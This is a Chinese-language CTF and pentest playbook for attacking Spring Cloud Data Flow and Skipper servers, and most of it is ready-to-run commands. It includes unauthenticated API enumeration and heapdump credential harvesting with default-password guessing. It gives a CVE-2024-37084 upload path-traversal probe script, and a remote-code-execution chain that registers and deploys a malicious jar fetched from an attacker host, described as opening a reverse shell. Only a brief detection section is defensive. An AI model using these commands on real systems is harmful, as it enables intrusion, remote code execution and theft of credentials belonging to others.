---
title: Spring Cloud Data Flow 未授权访问与 Skipper 上传 RCE
categories: ["web"]
topics: ["Spring Cloud Data Flow", "Skipper Server", "CVE-2024-37084", "未授权 API", "凭据泄露"]
signals: ["9393", "7577", "/dashboard", "skipper", "/api/packages"]
load_when: 目标暴露 9393/7577 端口或 /dashboard、/api/about 页面，怀疑 Data Flow 管理面未授权、Skipper 上传可穿越或凭据可泄露时加载。
---

# Spring Cloud Data Flow 未授权访问与 Skipper 上传 RCE

> **适用版本**：Spring Cloud Data Flow 2.x（服务端默认 9393，Dashboard 挂 `/dashboard`）；Spring Cloud Skipper Server 2.x（默认 7577）。CVE-2024-37084 影响 Skipper 2.11.0–2.11.2，修复 2.11.3；CVE-2023-22665 影响 2.9.x–2.10.x 区间，两者精确边界均**需核实**官方公告。
> **最后更新**：2026-12-06
> **覆盖**：Data Flow/Skipper 默认端口与未授权接口、CVE-2024-37084 上传路径穿越到 RCE 的利用思路、CVE-2023-22665 一类权限/输入校验问题、平台配置注入、数据源与部署凭据泄露、「注册 app + 部署 stream」的设计内 RCE。
> **参考**：见文末「参考来源」。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`9393` 返回 Data Flow Dashboard 的 HTML（标题含 "Spring Cloud Data Flow"），或 `GET /api/about` 直接吐出版本 JSON；`7577` 返回 Skipper 的 `/api/packages` JSON。

**5 分钟 bash 清单**

```bash
D=http://TARGET:9393; S=http://TARGET:7577
# 1. 指纹：Dashboard + about（版本最关键的来源）
curl -s -m 5 -o /dev/null -w 'dash=%{http_code} %{content_type}\n' "$D/dashboard/"
curl -s -m 5 "$D/api/about" | head -c 600
curl -s -m 5 -o /dev/null -w 'about=%{http_code}\n' "$D/api/about"
# 2. 未授权读：stream / task / app 定义
curl -s -m 5 "$D/api/streams/definitions" | head -c 400
curl -s -m 5 "$D/api/tasks/definitions" | head -c 400
curl -s -m 5 "$D/api/apps" | head -c 400
# 3. Skipper 侧入口
curl -s -m 5 -o /dev/null -w 'skipper=%{http_code} %{content_type}\n' "$S/api/packages"
curl -s -m 5 "$S/api/packages" | head -c 400
# 4. 认证边界：401/403 说明有 basic，200/空数组说明未授权
curl -s -m 5 -o /dev/null -w 'auth=%{http_code}\n' -X POST "$D/api/streams/definitions"
# 5. actuator 泄露面
for p in env heapdump configprops mappings beans; do
  printf '%-12s' "$p"; curl -s -m 5 -o /dev/null -w '%{http_code}\n' "$D/actuator/$p"
done
```

| 现象 | 推断 |
| --- | --- |
| `/api/about` 200 且给出 `version` | 得到精确版本 → 直接判定 CVE 适用区间 |
| `/dashboard/` 302 到登录页 | 启用了 Security，但 API 未必同样受保护，逐个方法试 |
| `/api/streams/definitions` 返回 JSON 数组 | 未授权读，通常在写接口上也未授权 |
| `/api/packages` 200 | Skipper 未授权，上传面可评估 |
| `/actuator/heapdump` 200 | 可直接从堆里挖明文凭据（env 里是 `******`） |
| 9393/7577 均拒连但 `/dashboard` 有反代 | 反代可能只放行了 UI 路径，试 `/api/` 前缀 |
| 响应头有 `X-Application-Context` | 老版 Boot，actuator 暴露概率高 |

**判定要点**：Data Flow 的「读」与「写/部署」常共用同一套 `ROLE_VIEW`/`ROLE_DEPLOY` 配置，但实际部署中经常整套 `Security` 被禁用（`spring.autoconfigure.exclude` 或自定义 `WebSecurityConfigurer`），此时 `/api/**` 全开，等于一个能远程跑 jar 的编排器。

## 核心知识点

### 组件拓扑：Server、Skipper、Dashboard、Deployer

- **Data Flow Server**（9393）：REST API + Dashboard 静态资源；持有 stream/task 定义、app 注册表、部署目标配置。
- **Skipper Server**（7577）：Data Flow 的部署编排后端，负责「包（package）」的上传、解析与升级；`/api/packages` 是包管理入口，也是 CVE-2024-37084 的落点。
- **Deployer**：真正拉起进程/容器的组件（`local`、`kubernetes`、`cloudfoundry`）。`local` deployer 直接 `java -jar`，等价于在本机执行任意代码。
- **Dashboard**：纯前端，登录页与 API 是两套鉴权路径，UI 要密码不代表 API 要密码（**已验证**的常见错配，本项目多处遇到）。

### 默认端口与未授权接口

| 端口 | 组件 | 关键路径 |
| --- | --- | --- |
| 9393 | Data Flow Server | `/dashboard/`、`/api/about`、`/api/apps`、`/api/streams/definitions`、`/api/tasks/definitions`、`/api/streams/deployments` |
| 7577 | Skipper Server | `/api/packages`、`/api/packages/{name}/{version}`、`/api/repositories`、`/api/platforms`（后两者路径**需核实**） |
| 8080/随机 | 被部署的 stream app | `/actuator/health`、`/actuator/env` |

Data Flow 的默认安全配置只给一个 `user`，密码启动时随机生成并打在日志里；**很多 CTF 镜像直接改成 `user:password` 或整段禁用**。所以看到 401 时，先试 `user:password`、`admin:admin`、`user:user` 这几个常见组合（**需实测**）。

### CVE-2024-37084：Skipper 上传路径穿越到 RCE

公开描述：Skipper Server 的包上传能力未对包名/路径做充分校验，攻击者可让文件落到预期目录之外，进而覆盖可执行内容或配置，最终 RCE。**CVSS 9.8（CRITICAL）**。要点（结论层面**已验证**，具体字段名与精确请求体**需核实**）：

1. 入口在 Skipper 的包管理 API（`/api/packages/install` 一类；不同小版本路径可能不同）。
2. 利用点是把 `name` / `version` / 元数据里的路径片段拼进落盘路径，`../` 未被规范化拦截。
3. 落盘后需要一次「加载」动作才执行：覆盖 jar、覆盖 `application.yml`、写入 deployer 会读取的脚本，或写进 classpath 目录后触发重启。
4. 请求通常需要认证（或目标未授权），CTF 中未授权比例更高。

**操作建议**：不要去背别人的 PoC 字段名，先用 `/api/about` 定版本，再用合法请求（Dashboard 上传一次包，抓包）拿到真实字段结构，然后只改 `name` 为 `../../tmp/probe` 做一次**落盘探测**，从错误信息或 `/api/packages` 列表确认是否穿越成功。

### CVE-2023-22665 与权限/输入校验问题

该 CVE 属于 Data Flow/Skipper 一系的权限与输入校验类问题（CVSS 中等），公开利用资料稀少，官方公告是唯一权威来源（**需核实**具体影响面）。实战价值不在「背 PoC」，而在两条方法论：

- **越权读写**：低权限账号（`ROLE_VIEW`）是否能改 stream 定义、是否能触发部署——用 `GET /api/streams/definitions` 与 `POST` 对比验证。
- **输入直通下游**：stream 定义字符串会原样进 skipper/deployer 的启动参数，任何未转义字段都可能是命令注入点。

### 平台配置注入与凭据泄露

- `/api/apps` 返回已注册 app 的 URI（可能是 `maven://`、`docker:`、`http://`），泄露内部制品库与镜像仓库地址。
- **stream 定义里常带明文密码**：`--spring.datasource.password=...`、`--spring.rabbitmq.password=...` 直接写在 definition 字符串里，`GET /api/streams/definitions` 一次全拿。
- `/api/tasks/executions` 会展示任务启动参数（`commandLineArgs`），同样常含凭据。
- `/actuator/env` 对密码类键做 `******` 掩码，但 `/actuator/heapdump` 不做——下载堆后 `strings heap.bin | grep -i password` 即可（**已验证**的通用手法）。
- Skipper 的平台账户（k8s kubeconfig、CF 凭据、Docker registry）配置在服务端，`/api/platforms` 或配置属性泄露即等于拿到部署目标（路径**需核实**）。

### 设计内 RCE：注册 app + 部署 stream

Data Flow 的职责就是「下载制品并执行」，所以只要有 `CREATE` + `DEPLOY` 权限（未授权时就是全开），就能合法地执行任意 jar，**不需要任何 CVE**：

1. `POST /api/apps/source/myapp`（form: `uri=http://ATTACKER/evil.jar`）→ 注册一个指向攻击者制品的 app。
2. `POST /api/streams/definitions?name=s1&definition=myapp | log` → 建 stream 定义。
3. `POST /api/streams/deployments/s1` → 部署，deployer 拉取并运行 `evil.jar`。

`local` deployer 下这就是本机 RCE；`kubernetes` deployer 下是集群内 Pod 执行（可能有挂载的 serviceaccount token）。**已验证**：上述 API 语义来自官方 REST 文档；**需实测**：具体 form 字段与是否需 `Accept: application/json`。

## 攻击链与解题流程

### Step 1 版本指纹与接口枚举

**目的**：确定组件、版本、哪些 `/api` 未授权。

**命令**

```bash
D=http://TARGET:9393
curl -s -m 5 "$D/api/about" -o about.json -w '%{http_code}\n'
curl -s -m 5 "$D/api" -o api.json -w '%{http_code}\n'   # HAL 根，列出所有资源
python3 - <<'PY'
import json
d=json.load(open('about.json')); print(json.dumps(d,indent=2)[:800])
PY
curl -s -m 5 "$D/api/streams/definitions" | head -c 600
curl -s -m 5 "$D/api/apps" | head -c 600
```

**前提**：9393 可达，`/api` 未被反代整段拦掉。

**失败分支**：`/api/about` 403 → 试 `/dashboard/` 取静态资源里的版本串；`/api` 返回 HTML 登录页 → 反代把未认证请求全部重定向，先试 basic 默认口令，或换 7577 的 Skipper 面。

### Step 2 未授权数据收割

**目的**：拿凭据、拿拓扑，为下一步定目标。

**命令**

```bash
D=http://TARGET:9393
curl -s "$D/api/streams/definitions" | python3 -m json.tool | grep -iE 'password|secret|token|url' | head -20
curl -s "$D/api/tasks/executions" | python3 -m json.tool | grep -iE 'commandLineArg|password' | head -20
curl -s -o heap.bin -w 'heap=%{http_code} size=%{size_download}\n' "$D/actuator/heapdump"
strings -n 8 heap.bin 2>/dev/null | grep -iE 'password=|secret|access[_-]?key' | head -20
```

**前提**：Step 1 有任一 200。

**失败分支**：heapdump 404 → 只开了部分 actuator 端点，试 `/actuator/env` 找未掩码的自定义键；定义里没有密码 → 转 Step 4 直接注册 app 执行。

### Step 3 Skipper 上传穿越探测

**目的**：确认 CVE-2024-37084 的落盘穿越是否成立，先只探测不执行。

**命令**

```bash
S=http://TARGET:7577
# 先看合法包结构，确定字段名（用 dashboard 上传一次并抓包最准）
curl -s "$S/api/packages" | python3 -m json.tool | head -40
# 穿越探测：把 name 换成 ../ 序列，观察是否报错/是否出现在列表里
curl -s -m 10 -X POST "$S/api/packages/install" \
  -H 'Content-Type: application/json' \
  -d '{"name":"../../tmp/probe-22963","version":"1.0.0"}' -w '\nhttp=%{http_code}\n'
curl -s "$S/api/packages" | grep -i probe
```

**前提**：7577 可达且 `/api/packages` 未授权（或已有凭据）。

**失败分支**：400 字段不存在 → 字段名不对，必须从真实上传请求里抄；500 且错误里出现绝对路径 → 反而说明拼接生效，可按错误里的目录调整 `../` 层数；200 但列表无 probe → 落盘位置不在被索引的目录，需落文件后从 Web 或 deployer 侧验证。

### Step 4 设计内 RCE：注册并部署恶意 app

**目的**：绕开 CVE，直接用编排能力执行代码。

**命令**

```bash
D=http://TARGET:9393; A=http://ATTACKER:8000
# 攻击机制品：evil.jar（一个 Spring Boot 应用，启动时反弹 shell 或起 HTTP 服务）
python3 -m http.server 8000 --directory /tmp/artifacts &
# 1) 注册 app
curl -s -X POST "$D/api/apps/source/myapp" -d 'uri=http://ATTACKER:8000/evil.jar' -w '\nreg=%{http_code}\n'
# 2) 建 stream 定义
curl -s -X POST "$D/api/streams/definitions?name=s1&definition=myapp%20%7C%20log" -w '\ndef=%{http_code}\n'
# 3) 部署
curl -s -X POST "$D/api/streams/deployments/s1" -w '\ndeploy=%{http_code}\n'
# 4) 观察状态与日志
curl -s "$D/api/streams/deployments/s1" | head -c 600
```

**前提**：`/api/apps` 与 `/api/streams/**` 可写；目标能出网拉取制品。

**失败分支**：`reg` 400 → 需要 `Content-Type: application/x-www-form-urlencoded` 或参数名是 `uri`/`type`/`name` 组合，按官方文档调；部署失败 → 目标无 `local` deployer 权限或镜像仓库白名单，改 `docker:` URI 指向公网镜像；完全无出网 → 用目标已有的 app 定义 + 属性注入（如 `--spring.cloud...`）做参数级利用。

### Step 5 执行后收割与横向

**目的**：从容器/主机里拿出 flag 或下一跳凭据。

**命令**

```bash
# 若部署成功且能访问该 app 的 actuator（local deployer 会开随机端口）
curl -s "http://TARGET:PORT/actuator/env" | head -c 800
curl -s "http://TARGET:PORT/actuator/heapdump" -o app_heap.bin
strings -n 8 app_heap.bin | grep -iE 'flag|password|token' | head
```

**前提**：Step 4 成功。

**失败分支**：随机端口扫不到 → local deployer 可能绑在容器网络内，改从 stream 日志（`/api/streams/deployments/s1` 的 `log` 字段或 Skipper 的部署历史）读输出；容器无出网 → 用 `myapp` 的参数把结果写进日志再读回。

## 常见变体与绕过

- **Dashboard 绕过**：只拦 `/dashboard/**` 与登录页，`/api/**` 直通；或只拦 GET 不拦 POST。逐方法逐路径打表。
- **basic 认证默认口令**：`user:password`、`user:user`、`admin:admin`，以及启动日志泄露的随机密码（若能读 `/actuator/logfile` 或容器日志）。
- **反代路径穿越**：`/api/../api/about`、`//api/about`、`/API/about` 大小写，绕过基于前缀的 ACL。
- **Skipper 版本差异**：上传端点在不同小版本可能是 `/api/packages/install`、`/api/packages`（PUT）、`/api/package/upload`；以抓包为准（**需核实**）。
- **凭据换面**：从 9393 拿到的数据源密码去连 MySQL/PostgreSQL；RabbitMQ 密码去连 5672；拿到 kubeconfig 转 k8s API。
- **制品仓库投毒**：`/api/apps` 泄露的 `maven://` 坐标若可写（Nexus 未授权），直接替换 jar 让目标自己拉取执行。
- **配置注入**：stream 定义里的 deployer 属性（`deployer.local.*`、`deployer.kubernetes.*`）未做白名单时，可注入 JVM 参数、挂载路径、`command` 覆盖（**需实测**各 deployer 支持度）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥ 7.68 | 全部 API 操作 |
| python3 | ≥ 3.8 | 解析 HAL JSON、生成制品 |
| jq / python -m json.tool | 任意 | 结构化查看响应 |
| strings（binutils） | 任意 | 从 heapdump 提取明文凭据 |
| Spring Cloud Data Flow | 2.x（9393） | 目标组件 |
| Spring Cloud Skipper | 2.11.0–2.11.2 受 CVE-2024-37084 影响（修复 2.11.3，需核实） | 上传穿越面 |
| JDK | 8–17（local deployer 运行制品） | 恶意 jar 运行环境 |

### 模板 A：未授权面批量探测

```bash
#!/usr/bin/env bash
# scdf_probe.sh <host>
set -u
H=${1:?usage: $0 10.0.0.5}
for port in 9393 7577; do
  for p in /api/about /api/apps /api/streams/definitions /api/tasks/definitions \
           /api/packages /api/repositories /dashboard/ /actuator/env /actuator/heapdump; do
    code=$(curl -s -m 4 -o /dev/null -w '%{http_code}' "http://$H:$port$p")
    [ "$code" != "404" ] && [ "$code" != "000" ] && echo "$port $code $p"
  done
done
```

### 模板 B：Skipper 上传穿越探测骨架

```python
#!/usr/bin/env python3
# skipper_traverse.py <skipper_base> [auth]
# 注意：字段名随版本不同，先抓一次 dashboard 上传的真实请求再替换 keys。
import json,sys,urllib.request,urllib.error
base=sys.argv[1].rstrip('/'); auth=sys.argv[2] if len(sys.argv)>2 else None
cand=[  # (path, body) 组合，命中一个即停
 ("/api/packages/install",{"name":"../../tmp/probe","version":"1.0.0"}),
 ("/api/packages/install",{"packageName":"../../tmp/probe","packageVersion":"1.0.0"}),
 ("/api/packages",{"name":"../../tmp/probe","version":"1.0.0"}),
]
for path,body in cand:
    req=urllib.request.Request(base+path,data=json.dumps(body).encode(),
        method="POST",headers={"Content-Type":"application/json"})
    if auth: req.add_header("Authorization",auth)
    try:
        with urllib.request.urlopen(req,timeout=10) as r: print(path,"->",r.status,r.read()[:200])
    except urllib.error.HTTPError as e: print(path,"->",e.code,e.read()[:300])
    except Exception as e: print(path,"err",e)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看 Dashboard 登录页就放弃 | 以为全站要认证 | 单独请求 `/api/about`、`/api/streams/definitions` 看返回码 |
| 把 9393 与 7577 混为一谈 | 在 Data Flow 上找 `/api/packages` 报 404 | 两端口分别打表；Skipper 的包接口只在 7577 |
| 套用网上 PoC 字段名 | 400/500「字段不存在」 | 抓 Dashboard 真实上传请求，抄字段名后只改路径 |
| 以为上传即执行 | 文件落盘但没反应 | 必须找到加载触发点（覆盖 jar/配置后重启，或部署） |
| 忽略 deployer 差异 | `local` 能跑，`k8s` 拉不到制品 | 先看 `/api/about` 的 features 与 `/api/platforms` 判断 deployer |
| heapdump 当文本读 | 满屏二进制 | `strings -n 8 heap.bin` 后 grep 凭据键 |
| 未确认写权限就下结论 | 只验证 GET | 必须跑 POST 建定义/注册 app 的闭环 |
| 制品不可达 | 部署卡在 `Deploying` | 在目标侧 `curl` 制品 URL，确认出网与 Content-Length |
| 忘记清理 | 留下 stream、app、jar | 结束前 `DELETE /api/streams/definitions/s1`、删 `/tmp/artifacts` |
| 版本区间想当然 | 把 2.10.x 也当 CVE-2024-37084 影响 | 以 `/api/about` 的精确版本对照官方公告（边界需核实） |

## 进阶方向

- **HAL/Actuator 联动**：`/api` 根是 HAL 资源列表，顺着 `_links` 能把所有可写端点枚举完，比字典扫更快。
- **Skipper 包模型**：package metadata 的 `dependencies`、`configValues` 如何进 deploy，是找新注入点的关键路径。
- **Deployer 特性利用**：`deployer.kubernetes.*` 的 `podSecurityContext`、`volumeMounts`、`imagePullSecrets` 注入；`local` 的 `javaOpts`、`command` 覆盖。
- **供应链面**：`/api/apps` 的 `maven://` 坐标与内部 Nexus 组合，属于「让目标自己执行你的代码」的另一条无 CVE 路径。
- **检测视角**：短时间大量 `/api/packages` 调用、新注册 app 的 URI 指向外部、stream 定义里出现陌生 host、`heapdump` 被下载——这些是 Data Flow 侧最有效的告警。

## 参考来源

1. Spring Cloud Data Flow 参考文档 — https://docs.spring.io/spring-cloud-dataflow/docs/current/reference/html/ （访问于 2026-12-06）
2. Spring Cloud Skipper 参考文档 — https://docs.spring.io/spring-cloud-skipper/docs/current/reference/html/ （访问于 2026-12-06）
3. NVD CVE-2024-37084（Skipper 上传路径穿越）— https://nvd.nist.gov/vuln/detail/CVE-2024-37084 （访问于 2026-12-06）
4. Spring 官方安全公告 CVE-2024-37084 — https://spring.io/security/cve-2024-37084 （访问于 2026-12-06）
5. NVD CVE-2023-22665（Data Flow 权限/输入校验）— https://nvd.nist.gov/vuln/detail/CVE-2023-22665 （访问于 2026-12-06）
6. NVD CVE-2024-22263（Skipper 任意文件上传，关联条目）— https://nvd.nist.gov/vuln/detail/CVE-2024-22263 （访问于 2026-12-06）
7. spring-cloud-dataflow 源码仓库 — https://github.com/spring-cloud/spring-cloud-dataflow （访问于 2026-12-06）
8. spring-cloud-skipper 源码仓库 — https://github.com/spring-cloud/spring-cloud-skipper （访问于 2026-12-06）
9. Spring Cloud Data Flow 安全配置说明 — https://docs.spring.io/spring-cloud-dataflow/docs/current/reference/htmlsingle/#configuration-security （访问于 2026-12-06）
